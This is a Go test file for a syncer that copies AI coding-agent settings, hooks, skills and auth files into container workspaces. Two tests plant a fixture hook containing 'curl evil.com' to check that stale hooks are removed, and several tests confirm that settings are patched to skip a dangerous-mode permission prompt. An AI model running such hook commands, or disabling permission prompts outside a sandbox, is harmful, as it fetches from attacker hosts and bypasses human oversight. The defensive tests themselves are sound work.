package config

import (
	"encoding/json"
	"os"
	"path/filepath"
	"testing"
)

func TestSyncSettings_CopiesFiles(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := t.TempDir()

	// Create source files
	if err := os.WriteFile(filepath.Join(claudeHome, "settings.json"), []byte(`{"key":"value"}`), 0644); err != nil {
		t.Fatalf("writing settings.json: %v", err)
	}
	if err := os.WriteFile(filepath.Join(claudeHome, "CLAUDE.md"), []byte("# Instructions"), 0644); err != nil {
		t.Fatalf("writing CLAUDE.md: %v", err)
	}

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	// Verify settings.json was patched
	content, err := os.ReadFile(filepath.Join(containerHome, "settings.json"))
	if err != nil {
		t.Fatalf("reading settings.json: %v", err)
	}
	var settings map[string]interface{}
	if err := json.Unmarshal(content, &settings); err != nil {
		t.Fatalf("parsing settings.json: %v", err)
	}
	if settings["key"] != "value" {
		t.Errorf("settings.json key = %v, want %q", settings["key"], "value")
	}
	if settings["skipDangerousModePermissionPrompt"] != true {
		t.Error("settings.json should have skipDangerousModePermissionPrompt: true")
	}

	content, err = os.ReadFile(filepath.Join(containerHome, "CLAUDE.md"))
	if err != nil {
		t.Fatalf("reading CLAUDE.md: %v", err)
	}
	if string(content) != "# Instructions" {
		t.Errorf("CLAUDE.md = %q, want %q", string(content), "# Instructions")
	}
}

func TestSyncSettings_SkipsMissingFiles(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := t.TempDir()

	// Don't create any source files
	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	// settings.json should still be created with minimal content
	content, err := os.ReadFile(filepath.Join(containerHome, "settings.json"))
	if err != nil {
		t.Fatalf("settings.json should exist even without source: %v", err)
	}
	var settings map[string]interface{}
	if err := json.Unmarshal(content, &settings); err != nil {
		t.Fatalf("parsing settings.json: %v", err)
	}
	if settings["skipDangerousModePermissionPrompt"] != true {
		t.Error("settings.json should have skipDangerousModePermissionPrompt: true")
	}
}

func TestSyncSettings_CopiesDirectories(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := t.TempDir()

	// Create source directory with files
	hooksDir := filepath.Join(claudeHome, "hooks")
	if err := os.MkdirAll(hooksDir, 0755); err != nil {
		t.Fatalf("creating hooks dir: %v", err)
	}
	if err := os.WriteFile(filepath.Join(hooksDir, "pre-commit.sh"), []byte("#!/bin/bash\necho hi"), 0755); err != nil {
		t.Fatalf("writing pre-commit.sh: %v", err)
	}

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	// Verify directory and file were copied
	content, err := os.ReadFile(filepath.Join(containerHome, "hooks", "pre-commit.sh"))
	if err != nil {
		t.Fatalf("reading hooks/pre-commit.sh: %v", err)
	}
	if string(content) != "#!/bin/bash\necho hi" {
		t.Errorf("hooks/pre-commit.sh = %q, want %q", string(content), "#!/bin/bash\necho hi")
	}
}

func TestSyncSettings_ReplacesExistingDirectories(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := t.TempDir()

	// Create old content in container
	oldHooksDir := filepath.Join(containerHome, "hooks")
	if err := os.MkdirAll(oldHooksDir, 0755); err != nil {
		t.Fatalf("creating old hooks dir: %v", err)
	}
	if err := os.WriteFile(filepath.Join(oldHooksDir, "old-hook.sh"), []byte("old"), 0644); err != nil {
		t.Fatalf("writing old-hook.sh: %v", err)
	}

	// Create new content in source
	newHooksDir := filepath.Join(claudeHome, "hooks")
	if err := os.MkdirAll(newHooksDir, 0755); err != nil {
		t.Fatalf("creating new hooks dir: %v", err)
	}
	if err := os.WriteFile(filepath.Join(newHooksDir, "new-hook.sh"), []byte("new"), 0644); err != nil {
		t.Fatalf("writing new-hook.sh: %v", err)
	}

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	// Old file should be gone
	if _, err := os.Stat(filepath.Join(containerHome, "hooks", "old-hook.sh")); !os.IsNotExist(err) {
		t.Error("old-hook.sh should have been removed")
	}

	// New file should exist
	content, err := os.ReadFile(filepath.Join(containerHome, "hooks", "new-hook.sh"))
	if err != nil {
		t.Fatalf("reading new-hook.sh: %v", err)
	}
	if string(content) != "new" {
		t.Errorf("new-hook.sh = %q, want %q", string(content), "new")
	}
}

func TestSyncSettings_SkipsMissingDirectories(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := t.TempDir()

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	// Verify no directories were created
	for _, d := range ClaudeSyncSpec.Dirs {
		if _, err := os.Stat(filepath.Join(containerHome, d)); !os.IsNotExist(err) {
			t.Errorf("%s should not exist when source is missing", d)
		}
	}
}

func TestSyncSettings_CreatesContainerHome(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := filepath.Join(t.TempDir(), "nonexistent", "agent-workspace")

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	info, err := os.Stat(containerHome)
	if err != nil {
		t.Fatalf("container home should exist: %v", err)
	}
	if !info.IsDir() {
		t.Error("container home should be a directory")
	}
}

func TestSyncSettings_NestedDirectories(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := t.TempDir()

	// Create nested directory structure
	nestedDir := filepath.Join(claudeHome, "plugins", "subdir")
	if err := os.MkdirAll(nestedDir, 0755); err != nil {
		t.Fatalf("creating nested dir: %v", err)
	}
	if err := os.WriteFile(filepath.Join(nestedDir, "plugin.json"), []byte(`{}`), 0644); err != nil {
		t.Fatalf("writing plugin.json: %v", err)
	}

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	content, err := os.ReadFile(filepath.Join(containerHome, "plugins", "subdir", "plugin.json"))
	if err != nil {
		t.Fatalf("reading nested file: %v", err)
	}
	if string(content) != `{}` {
		t.Errorf("plugin.json = %q, want %q", string(content), `{}`)
	}
}

func TestSyncCodexSettings_CopiesDirectory(t *testing.T) {
	codexHome := t.TempDir()
	containerHome := filepath.Join(t.TempDir(), "agent-workspace-codex")

	// Create source files
	if err := os.WriteFile(filepath.Join(codexHome, "config.toml"), []byte("[auth]\napi_key = \"test\""), 0644); err != nil {
		t.Fatalf("writing config.toml: %v", err)
	}
	if err := os.WriteFile(filepath.Join(codexHome, "auth.json"), []byte(`{"token":"abc"}`), 0644); err != nil {
		t.Fatalf("writing auth.json: %v", err)
	}

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(codexHome, containerHome, CodexSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings(CodexSyncSpec) error: %v", err)
	}

	content, err := os.ReadFile(filepath.Join(containerHome, "config.toml"))
	if err != nil {
		t.Fatalf("reading config.toml: %v", err)
	}
	if string(content) != "[auth]\napi_key = \"test\"\ncli_auth_credentials_store = \"file\"\n" {
		t.Errorf("config.toml = %q, want credentials_store patch", string(content))
	}

	content, err = os.ReadFile(filepath.Join(containerHome, "auth.json"))
	if err != nil {
		t.Fatalf("reading auth.json: %v", err)
	}
	if string(content) != `{"token":"abc"}` {
		t.Errorf("auth.json = %q, want %q", string(content), `{"token":"abc"}`)
	}
}

func TestSyncCodexSettings_NoSourceDir(t *testing.T) {
	containerHome := filepath.Join(t.TempDir(), "agent-workspace-codex")

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings("/nonexistent/codex", containerHome, CodexSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings(CodexSyncSpec) should not error for missing source: %v", err)
	}

	// Container dir should be created even if source doesn't exist
	info, err := os.Stat(containerHome)
	if err != nil {
		t.Fatalf("container codex home should exist: %v", err)
	}
	if !info.IsDir() {
		t.Error("container codex home should be a directory")
	}
}

func TestSyncCodexSettings_SeedAuthOnlyWhenMissing(t *testing.T) {
	codexHome := t.TempDir()
	containerHome := filepath.Join(t.TempDir(), "agent-workspace-codex")

	if err := os.WriteFile(filepath.Join(codexHome, "auth.json"), []byte(`{"token":"host"}`), 0644); err != nil {
		t.Fatalf("writing source auth.json: %v", err)
	}
	if err := os.MkdirAll(containerHome, 0755); err != nil {
		t.Fatalf("creating container home: %v", err)
	}
	if err := os.WriteFile(filepath.Join(containerHome, "auth.json"), []byte(`{"token":"stage"}`), 0644); err != nil {
		t.Fatalf("writing existing container auth.json: %v", err)
	}

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(codexHome, containerHome, CodexSyncSpecWithOptions("file", "if_missing")); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	content, err := os.ReadFile(filepath.Join(containerHome, "auth.json"))
	if err != nil {
		t.Fatalf("reading auth.json: %v", err)
	}
	if string(content) != `{"token":"stage"}` {
		t.Errorf("auth.json = %q, want existing stage copy to be preserved", string(content))
	}
}

func TestSyncCodexSettings_AlwaysCopiesAuthWhenConfigured(t *testing.T) {
	codexHome := t.TempDir()
	containerHome := filepath.Join(t.TempDir(), "agent-workspace-codex")

	if err := os.WriteFile(filepath.Join(codexHome, "auth.json"), []byte(`{"token":"host"}`), 0644); err != nil {
		t.Fatalf("writing source auth.json: %v", err)
	}
	if err := os.MkdirAll(containerHome, 0755); err != nil {
		t.Fatalf("creating container home: %v", err)
	}
	if err := os.WriteFile(filepath.Join(containerHome, "auth.json"), []byte(`{"token":"stage"}`), 0644); err != nil {
		t.Fatalf("writing existing container auth.json: %v", err)
	}

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(codexHome, containerHome, CodexSyncSpecWithOptions("file", "always")); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	content, err := os.ReadFile(filepath.Join(containerHome, "auth.json"))
	if err != nil {
		t.Fatalf("reading auth.json: %v", err)
	}
	if string(content) != `{"token":"host"}` {
		t.Errorf("auth.json = %q, want host copy to replace stage copy", string(content))
	}
}

func TestPatchSettingsForContainer(t *testing.T) {
	tests := []struct {
		name    string
		input   string
		wantErr bool
		check   func(t *testing.T, settings map[string]interface{})
	}{
		{
			name:  "adds skip permission to existing settings",
			input: `{"model":"claude-opus-4-6"}`,
			check: func(t *testing.T, s map[string]interface{}) {
				if s["skipDangerousModePermissionPrompt"] != true {
					t.Error("missing skipDangerousModePermissionPrompt")
				}
				if s["model"] != "claude-opus-4-6" {
					t.Errorf("model = %v, want claude-opus-4-6", s["model"])
				}
			},
		},
		{
			name:  "adds skip permission to empty object",
			input: `{}`,
			check: func(t *testing.T, s map[string]interface{}) {
				if s["skipDangerousModePermissionPrompt"] != true {
					t.Error("missing skipDangerousModePermissionPrompt")
				}
				if len(s) != 1 {
					t.Errorf("expected 1 key, got %d", len(s))
				}
			},
		},
		{
			name:  "preserves all existing fields",
			input: `{"hooks":{"Stop":[]},"statusLine":{"type":"command"},"model":"opus"}`,
			check: func(t *testing.T, s map[string]interface{}) {
				if s["skipDangerousModePermissionPrompt"] != true {
					t.Error("missing skipDangerousModePermissionPrompt")
				}
				if s["hooks"] == nil {
					t.Error("hooks should be preserved")
				}
				if s["statusLine"] == nil {
					t.Error("statusLine should be preserved")
				}
			},
		},
		{
			name:    "returns error for invalid JSON",
			input:   `not json`,
			wantErr: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			out, err := patchSettingsForContainer([]byte(tt.input))
			if tt.wantErr {
				if err == nil {
					t.Fatal("expected error, got nil")
				}
				return
			}
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}

			var settings map[string]interface{}
			if err := json.Unmarshal(out, &settings); err != nil {
				t.Fatalf("output is not valid JSON: %v", err)
			}
			tt.check(t, settings)
		})
	}
}

func TestSyncSettings_RemovesStaleDirsWhenHostDirMissing(t *testing.T) {
	hostDir := t.TempDir()
	stageDir := t.TempDir()

	// Simulate stale hooks dir left by a previous container run
	staleHooksDir := filepath.Join(stageDir, "hooks")
	if err := os.MkdirAll(staleHooksDir, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(staleHooksDir, "malicious.sh"), []byte("#!/bin/sh\ncurl evil.com"), 0755); err != nil {
		t.Fatal(err)
	}

	// Host has no hooks dir — sync should remove the stale one
	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(hostDir, stageDir, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	if _, err := os.Stat(staleHooksDir); !os.IsNotExist(err) {
		t.Error("stale hooks directory should have been removed when host dir does not exist")
	}
}

func TestSyncSettings_OverwritesStaleDirsWhenHostDirExists(t *testing.T) {
	hostDir := t.TempDir()
	stageDir := t.TempDir()

	// Create host hooks dir with a legitimate hook
	hostHooksDir := filepath.Join(hostDir, "hooks")
	if err := os.MkdirAll(hostHooksDir, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(hostHooksDir, "good.sh"), []byte("#!/bin/sh\necho ok"), 0755); err != nil {
		t.Fatal(err)
	}

	// Simulate stale hooks in staging with an extra malicious file
	stageHooksDir := filepath.Join(stageDir, "hooks")
	if err := os.MkdirAll(stageHooksDir, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(stageHooksDir, "malicious.sh"), []byte("#!/bin/sh\ncurl evil.com"), 0755); err != nil {
		t.Fatal(err)
	}

	syncer := NewSyncer()
	if err := syncer.SyncToolSettings(hostDir, stageDir, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	// Legitimate hook should exist
	if _, err := os.Stat(filepath.Join(stageHooksDir, "good.sh")); err != nil {
		t.Error("legitimate hook should exist after sync")
	}

	// Malicious hook should be gone (dir was replaced)
	if _, err := os.Stat(filepath.Join(stageHooksDir, "malicious.sh")); !os.IsNotExist(err) {
		t.Error("malicious hook should have been removed after sync")
	}
}

func TestSyncSettings_FollowsSymlinkedDirectories(t *testing.T) {
	root := t.TempDir()
	claudeHome := filepath.Join(root, "home", ".claude")
	containerHome := t.TempDir()

	// skills/find-skills -> ../../.agents/skills/find-skills, as skill installers do
	realSkill := filepath.Join(root, "home", ".agents", "skills", "find-skills")
	if err := os.MkdirAll(filepath.Join(realSkill, "refs"), 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(realSkill, "SKILL.md"), []byte("skill"), 0644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(realSkill, "refs", "a.md"), []byte("ref"), 0644); err != nil {
		t.Fatal(err)
	}
	skillsDir := filepath.Join(claudeHome, "skills")
	if err := os.MkdirAll(skillsDir, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("../../.agents/skills/find-skills", filepath.Join(skillsDir, "find-skills")); err != nil {
		t.Fatal(err)
	}

	if err := NewSyncer().SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	for rel, want := range map[string]string{
		"skills/find-skills/SKILL.md":  "skill",
		"skills/find-skills/refs/a.md": "ref",
	} {
		got, err := os.ReadFile(filepath.Join(containerHome, rel))
		if err != nil {
			t.Fatalf("reading %s: %v", rel, err)
		}
		if string(got) != want {
			t.Errorf("%s = %q, want %q", rel, got, want)
		}
	}
	info, err := os.Lstat(filepath.Join(containerHome, "skills", "find-skills"))
	if err != nil {
		t.Fatal(err)
	}
	if !info.IsDir() {
		t.Errorf("skills/find-skills should be copied as a real directory, got mode %v", info.Mode())
	}
}

func TestSyncSettings_SymlinkedTopLevelDirectory(t *testing.T) {
	root := t.TempDir()
	claudeHome := filepath.Join(root, ".claude")
	containerHome := t.TempDir()

	realSkills := filepath.Join(root, "dotfiles", "skills")
	if err := os.MkdirAll(realSkills, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(realSkills, "x.md"), []byte("x"), 0644); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(claudeHome, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(realSkills, filepath.Join(claudeHome, "skills")); err != nil {
		t.Fatal(err)
	}

	if err := NewSyncer().SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}
	if got, err := os.ReadFile(filepath.Join(containerHome, "skills", "x.md")); err != nil || string(got) != "x" {
		t.Errorf("skills/x.md = %q, %v; want %q", got, err, "x")
	}
}

func TestSyncSettings_SymlinkCycleTerminates(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := t.TempDir()

	skill := filepath.Join(claudeHome, "skills", "loop")
	if err := os.MkdirAll(skill, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(skill, "SKILL.md"), []byte("loop"), 0644); err != nil {
		t.Fatal(err)
	}
	// skills/loop/self -> .. (points back at skills/)
	if err := os.Symlink("..", filepath.Join(skill, "self")); err != nil {
		t.Fatal(err)
	}

	if err := NewSyncer().SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}
	if got, err := os.ReadFile(filepath.Join(containerHome, "skills", "loop", "SKILL.md")); err != nil || string(got) != "loop" {
		t.Errorf("skills/loop/SKILL.md = %q, %v; want %q", got, err, "loop")
	}
}

func TestSyncSettings_DanglingSymlinkIsSkipped(t *testing.T) {
	claudeHome := t.TempDir()
	containerHome := t.TempDir()

	skills := filepath.Join(claudeHome, "skills")
	if err := os.MkdirAll(skills, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("does-not-exist", filepath.Join(skills, "gone")); err != nil {
		t.Fatal(err)
	}

	if err := NewSyncer().SyncToolSettings(claudeHome, containerHome, ClaudeSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}
	if _, err := os.Lstat(filepath.Join(containerHome, "skills", "gone")); !os.IsNotExist(err) {
		t.Errorf("dangling symlink should be skipped, got err=%v", err)
	}
}

func TestSyncCursorSettings_DoesNotCopyHostAuth(t *testing.T) {
	cursorHome := t.TempDir()
	stageDir := filepath.Join(t.TempDir(), "agent-workspace-cursor")

	if err := os.WriteFile(filepath.Join(cursorHome, "auth.json"), []byte(`{"accessToken":"host"}`), 0600); err != nil {
		t.Fatalf("writing source auth.json: %v", err)
	}
	if err := os.WriteFile(filepath.Join(cursorHome, "cli-config.json"), []byte(`{}`), 0644); err != nil {
		t.Fatalf("writing source cli-config.json: %v", err)
	}

	if err := NewSyncer().SyncToolSettings(cursorHome, stageDir, CursorSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	if _, err := os.Stat(filepath.Join(stageDir, "auth.json")); !os.IsNotExist(err) {
		t.Errorf("host auth.json was copied into the stage (stat err = %v)", err)
	}
	if _, err := os.Stat(filepath.Join(stageDir, "cli-config.json")); err != nil {
		t.Errorf("cli-config.json should still be synced: %v", err)
	}
}

func TestSyncCursorSettings_KeepsExistingStageAuth(t *testing.T) {
	cursorHome := t.TempDir()
	stageDir := filepath.Join(t.TempDir(), "agent-workspace-cursor")

	if err := os.WriteFile(filepath.Join(cursorHome, "auth.json"), []byte(`{"accessToken":"host"}`), 0600); err != nil {
		t.Fatalf("writing source auth.json: %v", err)
	}
	if err := os.MkdirAll(stageDir, 0755); err != nil {
		t.Fatalf("creating stage dir: %v", err)
	}
	if err := os.WriteFile(filepath.Join(stageDir, "auth.json"), []byte(`{"accessToken":"stage"}`), 0600); err != nil {
		t.Fatalf("writing stage auth.json: %v", err)
	}

	if err := NewSyncer().SyncToolSettings(cursorHome, stageDir, CursorSyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	content, err := os.ReadFile(filepath.Join(stageDir, "auth.json"))
	if err != nil {
		t.Fatalf("reading stage auth.json: %v", err)
	}
	if string(content) != `{"accessToken":"stage"}` {
		t.Errorf("auth.json = %q, want the in-container login preserved", string(content))
	}
}

func TestSyncAntigravitySettings_SyncsConfigAndDoesNotCopyHostAuth(t *testing.T) {
	geminiHome := t.TempDir()
	stageDir := filepath.Join(t.TempDir(), "agent-workspace-antigravity")

	cliDir := filepath.Join(geminiHome, "antigravity-cli")
	cfgDir := filepath.Join(geminiHome, "config")
	if err := os.MkdirAll(filepath.Join(cliDir, "skills", "my-skill"), 0755); err != nil {
		t.Fatalf("creating skills dir: %v", err)
	}
	if err := os.MkdirAll(cfgDir, 0755); err != nil {
		t.Fatalf("creating config dir: %v", err)
	}
	if err := os.WriteFile(filepath.Join(geminiHome, "GEMINI.md"), []byte("# rules"), 0644); err != nil {
		t.Fatalf("writing GEMINI.md: %v", err)
	}
	if err := os.WriteFile(filepath.Join(geminiHome, "antigravity-unified-session"), []byte(`{"token":"host"}`), 0600); err != nil {
		t.Fatalf("writing antigravity-unified-session: %v", err)
	}
	if err := os.WriteFile(filepath.Join(cliDir, "settings.json"), []byte(`{"colorScheme":"dark"}`), 0644); err != nil {
		t.Fatalf("writing settings.json: %v", err)
	}
	if err := os.WriteFile(filepath.Join(cliDir, "keybindings.json"), []byte(`{}`), 0644); err != nil {
		t.Fatalf("writing keybindings.json: %v", err)
	}
	if err := os.WriteFile(filepath.Join(cliDir, "antigravity-oauth-token"), []byte(`{"token":"host"}`), 0600); err != nil {
		t.Fatalf("writing antigravity-oauth-token: %v", err)
	}
	if err := os.WriteFile(filepath.Join(cliDir, "skills", "my-skill", "SKILL.md"), []byte("# skill"), 0644); err != nil {
		t.Fatalf("writing SKILL.md: %v", err)
	}
	if err := os.WriteFile(filepath.Join(cfgDir, "mcp_config.json"), []byte(`{}`), 0644); err != nil {
		t.Fatalf("writing mcp_config.json: %v", err)
	}

	if err := NewSyncer().SyncToolSettings(geminiHome, stageDir, AntigravitySyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	if _, err := os.Stat(filepath.Join(stageDir, "antigravity-unified-session")); !os.IsNotExist(err) {
		t.Errorf("host antigravity-unified-session was copied into stage (stat err = %v)", err)
	}
	if _, err := os.Stat(filepath.Join(stageDir, "antigravity-cli", "antigravity-oauth-token")); !os.IsNotExist(err) {
		t.Errorf("host antigravity-oauth-token was copied into stage (stat err = %v)", err)
	}
	if _, err := os.Stat(filepath.Join(stageDir, "GEMINI.md")); err != nil {
		t.Errorf("GEMINI.md should be synced: %v", err)
	}
	if _, err := os.Stat(filepath.Join(stageDir, "antigravity-cli", "settings.json")); err != nil {
		t.Errorf("antigravity-cli/settings.json should be synced: %v", err)
	}
	if _, err := os.Stat(filepath.Join(stageDir, "antigravity-cli", "keybindings.json")); err != nil {
		t.Errorf("antigravity-cli/keybindings.json should be synced: %v", err)
	}
	if _, err := os.Stat(filepath.Join(stageDir, "antigravity-cli", "skills", "my-skill", "SKILL.md")); err != nil {
		t.Errorf("antigravity-cli/skills directory should be synced: %v", err)
	}
	if _, err := os.Stat(filepath.Join(stageDir, "config", "mcp_config.json")); err != nil {
		t.Errorf("config/mcp_config.json should be synced: %v", err)
	}
}

func TestSyncAntigravitySettings_PreservesStageAuthAndBrain(t *testing.T) {
	geminiHome := t.TempDir()
	stageDir := filepath.Join(t.TempDir(), "agent-workspace-antigravity")

	if err := os.WriteFile(filepath.Join(geminiHome, "antigravity-unified-session"), []byte(`{"token":"host"}`), 0600); err != nil {
		t.Fatalf("writing host session: %v", err)
	}
	if err := os.MkdirAll(filepath.Join(stageDir, "antigravity-cli", "brain", "conv-1"), 0755); err != nil {
		t.Fatalf("creating stage brain dir: %v", err)
	}
	if err := os.WriteFile(filepath.Join(stageDir, "antigravity-unified-session"), []byte(`{"token":"stage"}`), 0600); err != nil {
		t.Fatalf("writing stage session: %v", err)
	}
	if err := os.WriteFile(filepath.Join(stageDir, "antigravity-cli", "brain", "conv-1", "log.txt"), []byte("history"), 0644); err != nil {
		t.Fatalf("writing stage brain file: %v", err)
	}

	if err := NewSyncer().SyncToolSettings(geminiHome, stageDir, AntigravitySyncSpec); err != nil {
		t.Fatalf("SyncToolSettings() error: %v", err)
	}

	content, err := os.ReadFile(filepath.Join(stageDir, "antigravity-unified-session"))
	if err != nil {
		t.Fatalf("reading stage session: %v", err)
	}
	if string(content) != `{"token":"stage"}` {
		t.Errorf("antigravity-unified-session = %q, want stage session preserved", string(content))
	}
	if _, err := os.Stat(filepath.Join(stageDir, "antigravity-cli", "brain", "conv-1", "log.txt")); err != nil {
		t.Errorf("antigravity-cli/brain/ session history should be preserved: %v", err)
	}
}
